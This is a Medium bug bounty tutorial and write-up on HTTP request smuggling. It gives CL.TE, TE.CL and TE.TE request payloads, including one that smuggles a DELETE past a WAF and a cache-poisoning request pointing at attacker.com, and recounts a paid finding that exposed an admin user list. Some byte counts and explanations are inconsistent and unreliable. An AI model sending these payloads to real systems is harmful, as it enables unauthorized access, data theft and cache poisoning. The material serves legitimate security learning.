# HTTP Request Smuggling: From Basics to Bounty - Jayesh Kunwal

Source URL: https://medium.com/@jayeshkunwal/http-request-smuggling-from-basics-to-bounty-4a799f2e18c2
Scraped: 2026-12-24

---

[Sitemap](https://medium.com/sitemap/sitemap.xml)

[Open in app](https://play.google.com/store/apps/details?id=com.medium.reader&referrer=utm_source%3DmobileNavBar&source=---top_nav_layout_nav--------------------------------------------)

[Sign in](https://medium.com/m/signin?operation=login&redirect=https%3A%2F%2Fmedium.com%2F%40jayeshkunwal%2Fhttp-request-smuggling-from-basics-to-bounty-4a799f2e18c2&source=post_page---top_nav_layout_nav-----------------------global_nav---------------------)

[Homepage](https://medium.com/?source=---top_nav_layout_nav--------------------------------------------)

[Write](https://medium.com/m/signin?operation=register&redirect=https%3A%2F%2Fmedium.com%2Fnew-story&source=---top_nav_layout_nav-----------------------new_post_topnav---------------------)

[Search](https://medium.com/search?source=---top_nav_layout_nav--------------------------------------------)

[Sign in](https://medium.com/m/signin?operation=login&redirect=https%3A%2F%2Fmedium.com%2F%40jayeshkunwal%2Fhttp-request-smuggling-from-basics-to-bounty-4a799f2e18c2&source=post_page---top_nav_layout_nav-----------------------global_nav---------------------)

![Unknown user](https://miro.medium.com/v2/resize:fill:32:32/1*dmbNkD5D-u45r44go_cf0g.png)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:80:80/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---post_author_sidebar--4a799f2e18c2-----------------1053ddda21b4-------------------------)

## Jayesh kunwal

Bugcrowd Top #350 \| Application Security \| Android & iOS Pentester \| AI/LLM Security \| Reverse Eng \| Devsecops \| Threat Modeling \| Network \| Source Code Review

[Http Request Smuggling](https://medium.com/tag/http-request-smuggling?source=post_page---header_tags--4a799f2e18c2------------------------------------------)

[Bug Bounty](https://medium.com/tag/bug-bounty?source=post_page---header_tags--4a799f2e18c2------------------------------------------)

[Bugbounty Writeup](https://medium.com/tag/bugbounty-writeup?source=post_page---header_tags--4a799f2e18c2------------------------------------------)

[Bug Bounty Tips](https://medium.com/tag/bug-bounty-tips?source=post_page---header_tags--4a799f2e18c2------------------------------------------)

[Web Application Security](https://medium.com/tag/web-application-security?source=post_page---header_tags--4a799f2e18c2------------------------------------------)

# HTTP Request Smuggling: From Basics to Bounty

[![Jayesh kunwal](https://miro.medium.com/v2/da:true/resize:fill:32:32/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---byline--4a799f2e18c2------------------------------------------)

[Jayesh kunwal](https://medium.com/@jayeshkunwal?source=post_page---byline--4a799f2e18c2------------------------------------------)

18 min readAug 8, 2025

**Introduction**

Does the question always pop into your mind while learning about HTTP Request Smuggling _“_ **_Where should I even try this?_** _”_ or _“_ **_How do I identify scenarios or application behaviors that are vulnerable to this vulnerability?_** _”_

I’ve made it simple for you. Just like how **spotting a search bar or comment section** makes you think, _“_ **_This might be a good spot to test for XSS,_** _”_ there are certain signs in web applications that can hint, “ **Yes, this is where I should try HTTP Request Smuggling.**”

So let’s begin, we’ll start with the basics for our beginner audience. But, this isn’t just for beginners. it will give you crystal-clear clarity on HTTP Request Smuggling, no matter what your experience level.

## What’s a Frontend Server and Backend Server?

To understand HTTP Request Smuggling, it’s important to first know what we mean by **frontend server** and **backend server**.

### Frontend Server (Proxy or Load Balancer)

Think of the **frontend server** as the **security gate or receptionist** at a company.

- It receives all incoming requests from users.
- It **checks**, **filters**, or **redirects** those requests.
- It then forwards them to the correct backend server.

Examples: **Cloudflare, Varnish, NGINX, HAProxy**

It **doesn’t process the request fully** — it just passes it along to the backend.

### Backend Server (Where the Real Application Runs)

The **backend server** is like the **actual team inside the office** that handles your request.

- It runs the real business logic.
- It talks to the database.
- It generates the response you see in your browser.

Examples: **Apache, Tomcat, Node.js, Flask, Django**

This is the **brain of the app** — it processes the request and sends back the actual result.

### Why This Matters in HRS (HTTP Request Smuggling)

Sometimes the **frontend** and **backend** servers **disagree on how to read the same request**.

This mismatch is what allows an attacker to **sneak in a second hidden request**, leading to HTTP Request Smuggling.

> Before we talk about **HTTP Request Smuggling**, let’s understand the word **“smuggling.”**

In the real world, **smuggling** means when you hide something so well that security doesn’t notice it — Like hiding something illegal goods in your bag so that security guards don’t see it and you manage to get it inside without being stopped.

Now imagine doing something similar on the internet — but instead of hiding a physical item, you’re hiding an **extra HTTP request** inside a normal one.

That’s what **HTTP Request Smuggling** is.

### Simple Explanation:

When a web applications have **two servers working together**:

- A **frontend server** (like a proxy or load balancer)
- A **backend server** (where the real application runs)

Sometimes, these two servers **don’t fully agree** on how to read an incoming request like where it ends.

An attacker takes advantage of this mismatch by **sneaking in a hidden request** that the frontend thinks is fine, but the backend ends up processing **separately**.

> _Just like real-life smuggling — the dangerous part gets through, unnoticed._

### Core Idea:

> _You send_ **_one request_** _, but two servers (frontend + backend) interpret it_ **_differently_** _, causing the_ **_backend to process a second “smuggled” request_** _that you control._

## Why Does This Work?

Because proxies and backends **sometimes disagree** on:

- How to handle **Content-Length (** CL **) vs Transfer-Encoding (** TE **)**
- Where a request **ends**
- How to parse headers like CL, TE, whitespace, and newlines

This **desynchronization** is the root cause.

### Backend Setup Example

Press enter or click to view image in full size

![](https://miro.medium.com/v2/resize:fit:700/1*lF5WiChaZovAxrNIRXB1ag.png)

\[Client\] → \[Proxy/CDN/WAF\] → \[Backend Server\]

When you send a crafted smuggled request

- Proxy might think: “I’ve received one full request.”
- Backend thinks: “I see **two** requests in this body.”

This lets an attacker “smuggle” a hidden request into the backend.

## How to Detect the Attack Surface

Now that you understand the basics, let’s talk about **where** you should actually try HTTP Request Smuggling. Just like you look for input fields when testing for XSS, here are some real signs and behaviors in a web application that should make you think:

_“_ **_Wait, this might be worth testing for HTTP Request Smuggling!_** _”_

Here’s a quick outline to help you identify attack surface:

### Presence of Reverse Proxies or Load Balancers

If the application uses services like **Cloudflare, Akamai, HAProxy, NGINX**, or **AWS ELB**, there’s a good chance that a reverse proxy is sitting in front of the backend server — perfect conditions for a desynchronization.

### Multiple Requests Handled Over a Single Connection

If the server supports **HTTP/1.1 with keep-alive connections**, it might allow you to send multiple HTTP requests in a single TCP connection — a key requirement for request smuggling.

### Inconsistent Behavior in Request Handling

If some of your requests get stuck, timeout, or return unexpected responses? it’s a strong clue that the frontend and backend might not agree on where a request starts or ends.

### Use of Transfer-Encoding or Content-Length Headers

If you see headers like `Transfer-Encoding: chunked` or `Content-Length`, or both being accepted in requests — test it. Smuggling lives in the confusion between these two.

### Proxy-Specific Headers

Headers like `X-Forwarded-For`, `Via`, or `X-Real-IP` in HTTP request, suggest a proxy in the path. This often indicates a split between frontend and backend parsing logic — perfect for desynchronization testing.

### Application Running on Cloud Platforms

Apps behind **CDNs** (Content Delivery Network) or **microservices architectures** (e.g., apps hosted on Heroku, AWS, GCP, etc.) often involve chained proxies or API gateways — these setups are more prone to desynchronization bugs.

### Now that we’ve covered the theory, let’s shift gears to the **real-world clues** — the kind that should immediately make you think:

> _“This might be worth testing for HTTP Request Smuggling!”_

## So, Where Can You Try HTTP Request Smuggling?

Start by keeping an eye on **HTTP response headers**. These can silently reveal that your request passed through multiple layers a strong hint of a potential HRS setup.

### Look for These Headers in the Response:

- `X-Cache: HIT / MISS`

Indicates caching behavior, usually from a proxy or CDN like Varnish or CloudFront.
- `X-Served-By: varnish / cache-xyz`

Directly reveals that a caching layer (like Varnish) is involved.
- `Via: 1.1 varnish`

This tells you the request was routed through an intermediate proxy — exactly what we want.
- `X-Forwarded-For: ...`

Shows your request passed through a proxy that tracks original IPs. Another clear sign.

When you see headers like these, it’s a **green light** to start testing. They signal a multi-layer architecture where **frontend and backend may be parsing your request differently** — the perfect setup for HTTP Request Smuggling.

### **High-Risk Targets for HTTP Request Smuggling**

**CDN-backed Applications**

Apps running behind **CDNs (**(Content Delivery Network) **)** often have multiple components (CDN edge → proxy → origin) — a perfect setup for smuggling.

Watch for platforms like **Akamai, AWS CloudFront, Fastly, Cloudflare** _(rarely exploitable due to mitigations)_

Misalignment between CDN and origin server parsing can lead to this vulnerabilities.

**Applications That Accept Chunked Encoding**

Try sending this header:

```
Transfer-Encoding: chunked
```

If the server accepts it (i.e., doesn’t return a **400 Bad Request**), you’re on to something. Chunked encoding is a **common entry point** for request smuggling, especially when paired with a `Content-Length` header or other edge-case manipulations.

> Ready to get your hands dirty? we’ll walk through **how to craft and test smuggling payload**.

## Crafting HTTP Request Smuggling Payload

Now that you know _where_ to look, let’s dive into the **“how to actually test for HTTP Request Smuggling**”.

### The Goal:

Craft and send a HTTP request that appears complete to the frontend (such as a proxy or CDN), but is still parsed further by the backend allowing a hidden ‘smuggled’ request to sneak through.

To really grasp and exploit HTTP Request Smuggling, you need to understand how HTTP Request Smuggling works behind the scenes. Let’s break it down step by step with practical examples and clear explanations.

### Step 1: Crafting the Malicious Request

The attacker sends an HTTP request containing **conflicting headers**, such as `Content-Length` and `Transfer-Encoding: chunked`.

### Example Payload:

```
POST / HTTP/1.1
Host: example.com
Content-Length: 13
Transfer-Encoding: chunked

0

GET /secret HTTP/1.1
Host: example.com
```

### What’s Happening:

- `Content-Length: 13` tells the frontend proxy to read **exactly 13 bytes** of the request body — and then stop.
- `Transfer-Encoding: chunked` tells to the **backend** to ignore `Content-Length` and instead **parse the body in chunks**, where each chunk starts with its **hexadecimal size**, and the end is marked by a chunk of size `0`.

### Step 2: Front-End Proxy Interpretation

The **frontend proxy** (like a CDN, load balancer, or reverse proxy) prioritizes the `Content-Length` header and reads exactly 13 bytes.

### Proxy Behavior:

- It might **ignore or mishandle** the `Transfer-Encoding` header.
- It reads only `13` bytes (i.e., `0\n\nGET /private`) and forwards this as the full request to the backend server.

### Step 3: Back-End Server Interpretation

The **backend server**, on the other hand, **respects the**`Transfer-Encoding` **header** and processes the body as chunked.

### Backend Behavior:

- Reads the chunked body up to the terminating `0`.
- Then sees `GET /secret HTTP/1.1` as a **separate, new request** — sent within the same connection.

### Step 4: Exploitation

The backend server now **processes the second request** (`GET /secret`) as if it came directly from the client.

### Why This Works:

- **Session Carryover:** The backend may still associate the smuggled request with the same user session.
- **No Revalidation:** The backend assumes the **proxy already validated the request, and skips security checks.**
- **Trust Boundary Bypass:** The desynchronization between frontend and backend allows unauthorized requests to bypass validation mechanisms and get processed without proper checks..

## Manual Detection Techniques

Before jumping into automation, it’s important to understand how to **manually test for HTTP Request Smuggling**. Here’s a step-by-step approach to detect it the classic way — by observing how the server behaves when faced with crafted requests.

### Step 1: Try a Test Payload (CL.TE or TE.CL)

Let’s start with the most common technique — **CL.TE**, where the frontend server uses `Content-Length` and the backend uses `Transfer-Encoding`.

**CL.TE Example**:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 44
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
```

**What’s Happening:**

- The **frontend** sees `Content-Length: 44` and believes that’s the end of the request.
- The **backend** sees `Transfer-Encoding: chunked` and parses `0` as the end of the body, treating everything after as a new request.
- This **splits the request** into two — successfully smuggling the second `GET /admin` request.

> _If the backend processes both, you’ve successfully triggered request smuggling._

### Step 2: Watch the Behavior

Once you send a crafted HTTP Request Smuggling payload, the next step is to **carefully observe how the server behaves**.

You’re not going to get a clear success message; instead, you need to look for subtle **clues** that indicate desynchronization between the frontend (proxy) and backend server.

Here’s what to look for:

### 1\. Delayed or Duplicate Responses

- The server takes **longer than usual** to respond.
- Or it sends a **response twice** for a single request.

**Why this matters:**

desynchronization between proxy and backend can cause the proxy to **hold the connection open**, waiting for the backend to respond — or **replay the response** if it sees a second unexpected request.

### 2\. Unexpected Status Codes Flip-Flop

You may see something like this:

- **First response** (what the server returns after your smuggling payload): 404, 400, or 502
- **Second response** (what you get when you send a follow-up normal request but it may actually be a **delayed response to your smuggled request**.): 200 OK

lets break it down with an example.

You send the following payload in **Burp Suite Repeater**:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target.com
```

Although it looks like a single request, **you’ve actually embedded two requests in one**:

1. A **dummy/incomplete POST request** that ends quickly.
2. A **hidden GET request** to `/admin` — this is your **smuggled request**.

### What Happens on the Server Side

- The **frontend (proxy)** sees only the first request (because it trusts `Content-Length: 6`) and forwards just that.
- The **backend (origin server)** uses `Transfer-Encoding: chunked`, and parses further — reaching your **smuggled second request** (`GET /admin`).

Now, this smuggled request is **silently processed** by the backend, but **you won’t immediately see its response** because the frontend never expected it.

### So What Is the “Second Response”?

After sending the smuggling payload, you then send a **normal request**, like:

```
GET /home HTTP/1.1
Host: target.com
```

And **this new request triggers a strange response**, like:

- A `200 OK` with content you didn’t expect (maybe from `/admin`)
- A weirdly short or corrupted page
- A timeout or delayed reply

**That** is what we refer to as the **“second response”**.

It’s not really a response to your second request — it’s actually the **backend’s response to the smuggled request**, delivered **when you made another request**.

### Why It Happens

Because the frontend and backend are **desynced**, the backend might:

- Hold the smuggled response in the connection queue
- Deliver it **when you make your next request**
- Mix up request-response boundaries

This is exactly what attackers exploit — the misalignment.

**What this means:**

The **first part** of your smuggled payload (like POST / with junk data) gets rejected, hence the error.

But the **second part** (e.g., GET /admin) sneaks through and is **processed silently** by the backend.

Later, when you send a regular request, the backend might respond in a strange way (because it’s **out of sync** or still holding on to the previous smuggled request).

This **flip-flop in behavior** error followed by success is a **strong sign** that your smuggling payload **worked** and **confirm** that the frontend and backend are **not aligned** in how they parse requests — exactly what HRS exploits.

## Get Jayesh kunwal’s stories in your inbox

Join Medium for free to get updates from this writer.

Remember me for faster sign in

Once you’ve validated the behavior manually, you can move on to more advanced payload crafting and automation.

## Tools You Can Try

Once you understand the basics and manual techniques, it’s time to speed things up with some powerful tools that help detect and exploit HTTP Request Smuggling vulnerabilities more efficiently.

### 1\. HTTP Request Smuggler Extension in Burp Suite

- Automates testing for **CL.TE**, **TE.CL**, and **CL.CL** smuggling techniques.
- Highlights desync behaviors, split responses, and timing anomalies.
- Great for both black-box and semi-transparent testing.

**HTTP Request Smuggler** by James Kettle (PortSwigger)

Available in [Burp BApp Store](https://portswigger.net/bappstore/aaaa60ef945341e8a450217a54a11646)

### 2\. Turbo Intruder

- High-performance HTTP request engine for **custom** desynchronization **fuzzing at scale**.
- Ideal for crafting unusual or edge-case payloads (e.g., malformed chunk sizes, whitespace tricks, double line endings).
- Supports scripting in Python for advanced testing logic.

[Turbo Intruder](https://portswigger.net/research/turbo-intruder-embracing-the-billion-request-attack)

## Common Techniques to Try

When testing for HTTP Request Smuggling, your goal is to **confuse the frontend and backend** into interpreting the HTTP request differently.

Here are the **3 most common techniques**, along with a simple example for each.

### 1\. CL.TE (Content-Length + Transfer-Encoding)

- **Frontend trusts**: `Content-Length`
- **Backend trusts**: `Transfer-Encoding: chunked`

**Goal**: The frontend reads the request based on the `Content-Length`, but the backend keeps reading using chunked encoding — and ends up processing a second, hidden request.

### Example Payload:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /admin HTTP/1.1
Host: target.com
```

**What happens**:

- Frontend sees 6 bytes and thinks it’s done.
- Backend sees `Transfer-Encoding: chunked`, finishes the chunk (`0`), and processes the `GET /admin` as a **second request**.

### 2\. TE.CL (Transfer-Encoding + Content-Length)

- **Frontend trusts**: `Transfer-Encoding: chunked`
- **Backend trusts**: `Content-Length`

**Goal**: The frontend parses the request as chunked, but the backend uses the content length — so it may treat the end of your chunked body as part of the next request.

### Example Payload:

```
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 50
Connection: keep-alive

0

GET /admin HTTP/1.1
Host: target.com
```

**What happens**:

- Frontend respects chunked encoding and stops at `0`.
- Backend ignores chunking, trusts `Content-Length: 50`, and ends up reading **into your smuggled**`GET /admin`.

### 3\. TE.TE (Transfer-Encoding on both, but parsed differently)

- **Both frontend and backend use**: `Transfer-Encoding: chunked`
- But they **handle it differently** due to parser bugs, whitespace quirks, or malformed chunk sizes.

**Goal**: Both sides think they’re parsing chunked data, but small formatting differences confuse one of them — letting your second request slip through.

### Example Payload:

```
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Connection: keep-alive

5

Hello

0

GET /admin HTTP/1.1
Host: target.com
```

**What happens**:

- Frontend may see the chunked data and stop at `0`.
- Backend might mishandle the chunking and see `GET /admin` as part of a new request.

## Reminder:

No matter which technique you try:

- Always use **HTTP/1.1**
- Add header `Connection: keep-alive`
- Send a **follow-up request** after your payload to check for weird behavior

## Wrapping Up the Theory — Let’s Get Practical!

By now, you’ve learned:

✅ What HTTP Request Smuggling is (with real-world analogies)

✅ Why it happens (frontend-backend parsing mismatch)

✅ Where to find it (headers, proxies, chunked encoding support)

✅ How it works (with step-by-step payload breakdowns)

✅ What signs to look for (delayed responses, flip-flop status codes, poisoned connections)

✅ And which tools and techniques to use

But all this knowledge is just theory until you **actually test it out**.

> So, let’s roll up our sleeves and dive into:

## How to Test HTTP Request Smuggling in Burp Suite

Once you’ve identified a potential target for HRS, Burp Suite Repeater is your go-to tool to manually test for desynchronization issues.

### Step-by-Step Guide:

### Step 1: Set Protocol to HTTP/1.1 and Enable Keep-Alive

- In Burp Repeater, make sure, the request uses `HTTP/1.1`
- Add header `Connection: keep-alive`

**_Why?_**

HRS works best when the same TCP connection stays open.

`keep-alive` ensures the frontend doesn’t close the connection after one request.

### Step 2: Craft a Smuggling Payload

Let’s try a **CL.TE** payload — where the **frontend uses**`Content-Length`, but the **backend uses**`Transfer-Encoding`:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 49
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /admin HTTP/1.1
Host: target.com
```

_What this does:_

You’re sending **two requests in one**:

- A dummy `POST` request
- A hidden `GET /admin` that might sneak into the backend

### Step 3: Send and Observe Carefully

After sending the crafted payload, check for **anomalies**:

### Things to watch for:

**Delayed response**

➤ Indicates the backend is confused or waiting for more data.

**Duplicate or strange responses**

➤ Like two 200 OKs, or content from the wrong endpoint.

**Status flip-flop**

➤ First response is 400/502, next request gives unexpected 200.

**Follow-up test:**

➤ After the payload, send a normal request (e.g., `GET /home`).

If the response looks odd — your smuggled request might have been executed earlier.

## Sign of Success:

- A delayed response or timeout.
- The second (smuggled) request being processed by the backend.
- Responses that don’t match your original request.

## What You Can Achieve With HTTP Request Smuggling (Real-World Style)

You might be wondering:

> “Okay, I can smuggle a hidden request… but what can I actually do with it?”

Let’s break it down with **realistic examples,** so you can see just how powerful HTTP Request Smuggling can be in the wild.

### 1\. Bypass Login to Access Hidden Pages

**Imagine:**

A website has an admin panel at `/admin`, and only logged-in users can access it.

But using HRS, you smuggle a hidden `GET /admin` request right after a dummy POST request.

If the backend trusts the connection (maybe it’s already authenticated), it processes the smuggled request **without rechecking your login**.

> **_Result:_** _You access the admin panel without having admin privilege._

### 2\. Hijack Another User’s Session

**Let’s say:**

User A is browsing their account, and you smuggle a `GET /profile` request into **their open connection** (e.g., on a shared CDN).

If your request sneaks in just before theirs finishes, it may run **as them**, using **their session**.

> **_Result:_** _You get access to their private profile, orders, or data._

### 3\. Cache Poisoning: Everyone Gets Your Response

**Imagine a scenario:**

A site uses CloudFront to cache responses. You smuggle a malicious request like

```
GET /?page=home HTTP/1.1
Host: site.com
X-Forwarded-Host: attacker.com
```

Now, the backend builds the page with **your Host header**, and the proxy **caches that response**.

> **_Result:_** _Now, everyone who visits the homepage sees a page pointing to your domain phishing, redirect, fake login; all possible._

### 4\. WAF Bypass: Sneaking Past the Guards

**Normally:**

You can’t send `DELETE /users/123` — the WAF blocks it.

But with HRS, you send a smuggled payload that the WAF doesn’t parse correctly:

```
POST / HTTP/1.1
Content-Length: 6
Transfer-Encoding: chunked

0

DELETE /users/123 HTTP/1.1
```

The WAF thinks it’s a normal POST. The backend sees the smuggled `DELETE`and executes it.

> **_Result:_** _WAF says “all clear,” but the backend just deleted a user._

### 5\. Touch Internal-Only Endpoints

Some apps have private APIs like `/internal/config` or `/debug/status`. They’re never meant to be hit from the outside.

But HRS lets you do just that by smuggling internal-only requests through the trusted proxy.

> **_Result:_** _You gain internal visibility or even control configurations meant only for devs or services._

— — — — — — — — — — — — — — — — — — — — —

### **Lets walkthrough from one of my resent finding of HTTP Request Smuggling**

## HTTP Request Smuggling leads to **Privilege Escalation**

I was testing a web application that had **three user roles**: Client, Merchant, Admin. While logged in as a **customer**, I started exploring different parts of the application. That’s when something in the response headers caught my attention:

```
X-Azure-Ref: 0abcxyz
X-Azure-RequestId: abc123
```

That was my first clue.

It immediately hit me: _“Looks like Azure Front Door is sitting in front of this app — that means I could be dealing with a frontend-backend architecture. Time to test for HTTP Request Smuggling!”_

### Attempt 1: The Obvious CL.TE — Didn’t Work

I began with the classic `CL.TE` payload:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /profile HTTP/1.1
Host: target.com
```

After sending this, I followed up with a normal request (like `GET /home`) to observe any unusual behavior.

**Result?** Everything was normal. No delay, no content leakage the frontend and backend were clearly in sync.

### Attempt 2: Tried TE.CL, TE.TE — Still Nothing

Next, I tried with:

- `TE.CL`: `Transfer-Encoding: chunked` and `Content-Length: 50`
- Header tricks: extra spaces like `Transfer-Encoding : chunked`
- Mixed casing: `transfer-encoding`, `TRANSFER-ENCODING`
- Different line endings: `\n` vs `\r\n`

**Still nothing.** Azure Front Door was doing a good job for parsing and sanitizing requests.

### Breakthrough: Chunk Size Confusion + Line Ending Trickery

Then I remembered — **modern proxies can be picky about formatting**, but they’re not perfect.

So I slightly modified the payload:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

00000000
GET /profile HTTP/1.1
Host: target.com
```

**What changed:**

- `00000000` instead of just `0` → to confuse the backend parser
- No extra `\r\n` after chunk terminator
- Kept chunk body minimal

Then, I sent a follow-up request like:

```
GET /home HTTP/1.1
Host: target.com
```

And this time…

- The response was **delayed**
- It showed **unexpected content**
- And it **looked like it came from**`/profile`

That was it. I found the vulnerable desync point.

### The Real Exploit: Privilege Escalation via Smuggling

As the vulnerable entry point confirmed, I wanted to go further.

As I mentioned earlier, the application had **three roles**. While still logged in as a **customer**, I opened a new incognito session and logged in as an **admin**.

There, I discovered a high-privilege endpoint:

```
GET /admin/user/list
```

I copied this URL and opened it in my **customer session** as expected, I got a **403 Forbidden**.

But then I crafted this smuggling payload using the same entry point:

```
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked
Connection: keep-alive

00000000
GET /admin/user/list HTTP/1.1
Host: target.com
```

And followed it up with:

```
GET /home HTTP/1.1
Host: target.com
```

**Boom!** I received a `200 OK` and a response containing **all user list with ther email and mobile numbers** even though I was logged in as a customer!

## Why It Worked

- **Azure Front Door (frontend)** stopped reading at `Content-Length: 6` and thought the request ended
- **The backend** kept parsing due to `Transfer-Encoding: chunked` and interpreted the next line (`GET /admin/user/list`) as a second request
- Since the request came from an existing, authenticated session **no revalidation was triggered**

This is classic HTTP Request Smuggling behavior.

> _Reported → Validated → Paid $$$_

— — — — — — — — — — — — — — — — — — — — — -

## Final Pro Tips — HTTP Request Smuggling

Before you close the tab and dive into your next target, here are some final pro tips to keep in mind while hunting for HTTP Request Smuggling vulnerabilities. These insights come from real-world testing and can help you spot issues others might miss:

### 1\. Always Read the Response Headers

Headers like `Via`, `X-Cache`, `X-Served-By`, and `X-Forwarded-For` are gold. They hint that your request is passing through **multiple layers** (proxies, CDNs, load balancers) — the ideal setup for HRS.

### 2\. Use HTTP/1.1 and Keep-Alive

Request smuggling typically **requires persistent connections**. Always test with `Connection: keep-alive` and ensure your client supports **HTTP/1.1**. Tools like Burp Suite Repeater (with automatic settings turned off) or `nc` give you better control.

### 3\. Test for Both CL.TE and TE.CL Variants

Don’t stop at just one method:

- **CL.TE** → Frontend uses `Content-Length`, backend uses `Transfer-Encoding`.
- **TE.CL** → The opposite.
- Sometimes even **TE.TE** can be exploitable when both ends interpret chunked encoding differently.

Try them all — even if the first fails.

### 4\. Inject Harmless Endpoints First

Start by smuggling simple `GET / HTTP/1.1` or `/robots.txt` requests.

Once you confirm the behavior, move on to more sensitive targets like `/admin`, `/api/internal`, or `/debug`.

### 5\. Chain with Business Logic or Privilege Issues

HRS alone is powerful, but **combined with broken access control** or **session mismanagement**, it becomes lethal.

Example: Use HRS to access an admin-only endpoint **while logged in as a normal user**.

### 6\. Watch Out for 400, 404, 502, or Delayed Responses

Weird or inconsistent status codes are **red flags**. If a smuggled request causes a timeout, a backend crash, or a sequence of unexpected responses — you’re likely on the right track.

### 7\. Use Timing to Confirm Desynchronization

If you’re unsure whether a smuggled request is working, send a **follow-up request** and look for:

- Delays
- Skipped responses
- Incorrect content returned

These are signs your earlier request broke the backend parsing logic.

### 8\. Try Manually Before Automating

Automation is great (Burp’s **HTTP Request Smuggler** and **Turbo Intruder** are amazing), but **manual testing** helps you understand the behavior deeply. Start small, then scale.

### 9\. Don’t Rely Only on Visible Endpoints

Sometimes, the real vulnerable path isn’t something you can directly access — it might be hidden behind:

- API gateways
- Internal services
- Old/legacy endpoints

Try smuggling less common requests like `OPTIONS`, `TRACE`, or even random paths the backend might unexpectedly respond, revealing a vulnerability.

### 10\. Don’t Give Up Too Early

HTTP Request Smuggling can be **subtle and inconsistent**. If your first payload doesn’t work, tweak line breaks, header casing, whitespace, chunk sizes, or even add a dummy body.

**Persistence often pays off.**

## Wrapping Up

HTTP Request Smuggling is not just about crafting clever payloads it’s about **thinking like the proxy and the backend**, and using that mismatch to your advantage.

Keep exploring, keep testing, and most importantly — **stay curious.**

Stay tuned !!

[Http Request Smuggling](https://medium.com/tag/http-request-smuggling?source=post_page---footer_tags--4a799f2e18c2------------------------------------------)

[Bug Bounty](https://medium.com/tag/bug-bounty?source=post_page---footer_tags--4a799f2e18c2------------------------------------------)

[Bugbounty Writeup](https://medium.com/tag/bugbounty-writeup?source=post_page---footer_tags--4a799f2e18c2------------------------------------------)

[Bug Bounty Tips](https://medium.com/tag/bug-bounty-tips?source=post_page---footer_tags--4a799f2e18c2------------------------------------------)

[Web Application Security](https://medium.com/tag/web-application-security?source=post_page---footer_tags--4a799f2e18c2------------------------------------------)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:96:96/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---post_author_info--4a799f2e18c2------------------------------------------)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:128:128/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---post_author_info--4a799f2e18c2------------------------------------------)

[**Written by Jayesh kunwal**](https://medium.com/@jayeshkunwal?source=post_page---post_author_info--4a799f2e18c2------------------------------------------)

[88 followers](https://medium.com/@jayeshkunwal/followers?source=post_page---post_author_info--4a799f2e18c2------------------------------------------)

[4 following](https://medium.com/@jayeshkunwal/following?source=post_page---post_author_info--4a799f2e18c2------------------------------------------)

Bugcrowd Top #350 \| Application Security \| Android & iOS Pentester \| AI/LLM Security \| Reverse Eng \| Devsecops \| Threat Modeling \| Network \| Source Code Review

## Responses (2)

![Unknown user](https://miro.medium.com/v2/resize:fill:32:32/1*dmbNkD5D-u45r44go_cf0g.png)

Write a response

[What are your thoughts?](https://medium.com/m/signin?operation=register&redirect=https%3A%2F%2Fmedium.com%2F%40jayeshkunwal%2Fhttp-request-smuggling-from-basics-to-bounty-4a799f2e18c2&source=---post_responses--4a799f2e18c2---------------------respond_sidebar---------------------)

[![Jose C.](https://miro.medium.com/v2/resize:fill:32:32/1*EsgqIcQPOYVxwL8mldhG3Q@2x.jpeg)](https://medium.com/@g33kyf3z?source=post_page---post_responses--4a799f2e18c2----0--------------------------------------)

[Jose C.](https://medium.com/@g33kyf3z?source=post_page---post_responses--4a799f2e18c2----0--------------------------------------)

[Jan 8](https://medium.com/@g33kyf3z/excellent-breakdown-on-this-type-of-vulnerability-really-enjoyed-reading-article-d7ee5b0d057e?source=post_page---post_responses--4a799f2e18c2----0--------------------------------------)

```
Excellent breakdown on this type of vulnerability. Really enjoyed reading article.
```

3

[![Manish [pikachu]](https://miro.medium.com/v2/resize:fill:32:32/1*GmXz1SFLyRBqZ-kcVIAFbQ.jpeg)](https://medium.com/@secnish?source=post_page---post_responses--4a799f2e18c2----1--------------------------------------)

[Manish \[pikachu\]\
\
he/him](https://medium.com/@secnish?source=post_page---post_responses--4a799f2e18c2----1--------------------------------------)

[Aug 22](https://secnish.medium.com/kudos-mate-on-the-bounty-i-serously-enjoyed-learning-it-66b221b8aff2?source=post_page---post_responses--4a799f2e18c2----1--------------------------------------)

```
Kudos mate on the bounty, i serously enjoyed learning it. I almost did it before to reach a appsettings json file and ended up harvesting working credentials. A whole attack chain to hop into the mail servers to malware delivery, an authorized assessment.
```

21

## More from Jayesh kunwal

![Cache Poisoning: From Cache Hits to Bounty](https://miro.medium.com/v2/resize:fit:679/format:webp/1*Wny45lAaHzC_kMGLrbvMRA.png)

[![Jayesh kunwal](https://miro.medium.com/v2/resize:fill:20:20/0*Q9GXLeyqpM_lxt2t)](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----0---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

[Jayesh kunwal](https://medium.com/@jayeshkunwal?source=post_page---author_recirc--4a799f2e18c2----0---------------------6a946396_b14d_462f_873c_47d8f40110bf-----------------)

·

Jul 13

[**Cache Poisoning: From Cache Hits to Bounty**\
\
